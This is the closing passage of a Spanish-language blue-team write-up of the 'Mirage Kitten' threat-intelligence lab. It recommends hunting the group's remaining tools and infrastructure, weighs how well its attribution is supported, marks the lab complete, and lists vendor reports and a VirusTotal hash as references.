Más allá de este hash, el equipo debe cazar el resto del toolset (TWOSTROKE, BridgeHead, ArcBridge, el túnel SSH en `wtsapi32.dll`) y la infraestructura derivada de `aecert[.]org`. Las afirmaciones más defendibles son las corroboradas con evidencia primaria (hashes, mutex, URIs, cadena de side-loading); la atribución estatal depende de vendors distintos a Kaspersky.

### ✅ Máquina completada

<img width="973" height="854" alt="Mirage Kitten completada - edwardpenalo" src="https://github.com/user-attachments/assets/128184d0-823a-460c-99ad-71948e232829" />

Investigación completada el **1 de diciembre de 2026** (25 puntos, dificultad Easy, categoría TI).

---

## Referencias

- Kaspersky Securelist — [Mirage Kitten: new tools](https://securelist.com/mirage-kitten-new-tools/120811/)
- Group-IB — [Tortoiseshell: New Toolset and Operational Infrastructure Exposed](https://www.group-ib.com/blog/tortoiseshell-apt-toolset-infrastructure/)
- Palo Alto Unit 42 — [Tracking Iranian APT Screening Serpens' 2026 Espionage Campaigns](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- Microsoft Security Insider — [Smoke Sandstorm](https://www.microsoft.com/en-us/security/security-insider/threat-landscape/smoke-sandstorm)
- Check Point Research — [Nimbus Manticore Deploys New Malware Targeting Europe](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- Nextron Systems — [Detecting Nimbus Manticore and their sideloading infection chains](https://www.nextron-systems.com/2026/06/01/detecting-nimbus-manticore-and-their-sideloading-infection-chains/)
- VirusTotal — [24771d0a…6629ed9](https://www.virustotal.com/gui/file/24771d0a69e442b9493ab1406e0253be1acd31d83f593177fd736f7f6d629ed9/details)
- ThreatCluster — [Mirage Kitten malware cluster](https://threatcluster.io/cluster/cybersecurity-researchers-uncover-mirage-kitten-malware-swee-c099231a)
- yankywilson — [mirage-kitten-toolkit / 05-indicators.md](https://github.com/yankywilson/mirage-kitten-toolkit/blob/main/05-indicators.md)
- Blue Team Labs Online — [Mirage Kitten](https://blueteamlabs.online/home/investigation/mirage-kitten-441425e2b2)
